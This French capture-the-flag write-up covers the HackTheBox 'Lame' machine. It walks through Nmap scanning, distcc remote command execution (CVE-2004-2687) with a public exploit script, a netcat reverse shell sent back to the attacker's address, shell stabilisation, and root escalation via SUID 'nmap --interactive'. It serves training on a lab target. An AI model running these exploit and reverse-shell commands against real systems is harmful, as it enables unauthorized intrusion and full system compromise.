---
description: >-
  Lame HackTheBox Easy Linux machine writeup covering exploitation Port 3632 - distcc [CVE-2004-2687} and abusing SUID Nmap (privilege escalation), with practical commands, foothold analysis, and privilege escalation notes.
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Lame HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/Lame" %}

{% hint style="warning" %}
**Skills:**

* Explotation Port 3632 - distcc \[CVE-2004-2687}
* Abusing SUID Nmap (Privilege Escalation)
{% endhint %}

## Reconnaissance

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (2648).png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (2649).png" alt="" width="563"><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap:

```bash
nmap -p- --open -sS -n -Pn --min-rate 5000 -vvv 10.10.10.3 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (2650).png" alt=""><figcaption></figcaption></figure>

**Analyse des ports ouverts avec extractPorts:**

Utilisation de la fonction extractPorts pour afficher de manière synthétique les ports ouverts et les copier dans le clipboard.

<figure><img src="../../../.gitbook/assets/image (2651).png" alt="" width="563"><figcaption></figcaption></figure>

**Scan de la version des ports avec Nmap:**

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p21,22,139,445,3632 10.10.10.3 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (2652).png" alt=""><figcaption></figcaption></figure>

### Port 3632 - distccd

> Distcc est un outil permettant d'accélérer le processus de compilation en utilisant les ressources inutilisées d'autres ordinateurs du réseau. Lorsqu'il est configuré sur une machine, celle-ci peut distribuer ses tâches de compilation à d'autres systèmes exécutant le démon distccd et disposant d'un compilateur compatible.

#### Vulnerability identifiée

La version 4.2.4 de distccd écoute sur le port 3632 et est vulnérable à CVE-2004-2687. Cette vulnérabilité permet à un attaquant d'exécuter des commandes arbitraires avec les privilèges de l'utilisateur sous lequel le démon s'exécute (souvent un utilisateur non privilégié, mais cela peut varier selon la configuration).

#### Vérification de la vulnérabilité

Pour confirmer la présence de la vulnérabilité, nous utilisons le script Nmap suivant :

```bash
nmap -p 3632 10.10.10.3 --script distcc-cve2004-2687
```

Le résultat indique que le serveur est effectivement vulnérable.

<figure><img src="../../../.gitbook/assets/image (2654).png" alt=""><figcaption></figcaption></figure>

### Explotation

#### Exécution d'un script Python

Pour exploiter la vulnérabilité, nous utilisons le script Python suivant :

{% embed url="https://github.com/angelpimentell/distcc_cve_2004-2687_exploit" %}

```bash
python3 main.py -i 10.10.10.3 -p 3632
```

Cela nous permet d'exécuter des commandes arbitraires sur la machine cible.

<figure><img src="../../../.gitbook/assets/image (2655).png" alt=""><figcaption></figcaption></figure>

#### Exécution d'une reverse shell

Nous écoutons sur le port 443 :

```bash
nc -nlvp 443
```

Nous exécutons la commande suivante depuis la machine cible pour établir la connexion :

```bash
nc 10.10.14.26 443 -e /bin/bash
```

<figure><img src="../../../.gitbook/assets/image (2656).png" alt=""><figcaption></figcaption></figure>

#### Traitement du terminal

```bash
script /dev/null -c bash
#contrôle Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/image (2657).png" alt="" width="563"><figcaption></figcaption></figure>

## Privilege Escalation

### SUID - Nmap

#### Recherche des fichiers SUID

Nous cherchons les fichiers avec le bit SUID activé en utilisant la commande suivante :

```bash
find / -perm -4000 2>/dev/null
```

<figure><img src="../../../.gitbook/assets/image (886).png" alt=""><figcaption></figcaption></figure>

#### Identification de Nmap

Parmi les fichiers listés, nous trouvons **Nmap**.

#### Exploitation

Nmap peut être utilisé en mode interactif pour exécuter des commandes en tant que root. Voici les étapes :

Lancer Nmap en mode interactif :

```bash
nmap --interactive
```

Exécuter des commandes comme root, par exemple :

```bash
!whoami
```

Cela affiche "root".

<figure><img src="../../../.gitbook/assets/image (887).png" alt="" width="563"><figcaption></figcaption></figure>

Obtenir un shell root :

```bash
!sh
```

Une fois dans le shell root, accédez au fichier **root.txt** pour récupérer le flag.

<figure><img src="../../../.gitbook/assets/image (888).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (889).png" alt="" width="488"><figcaption></figcaption></figure>
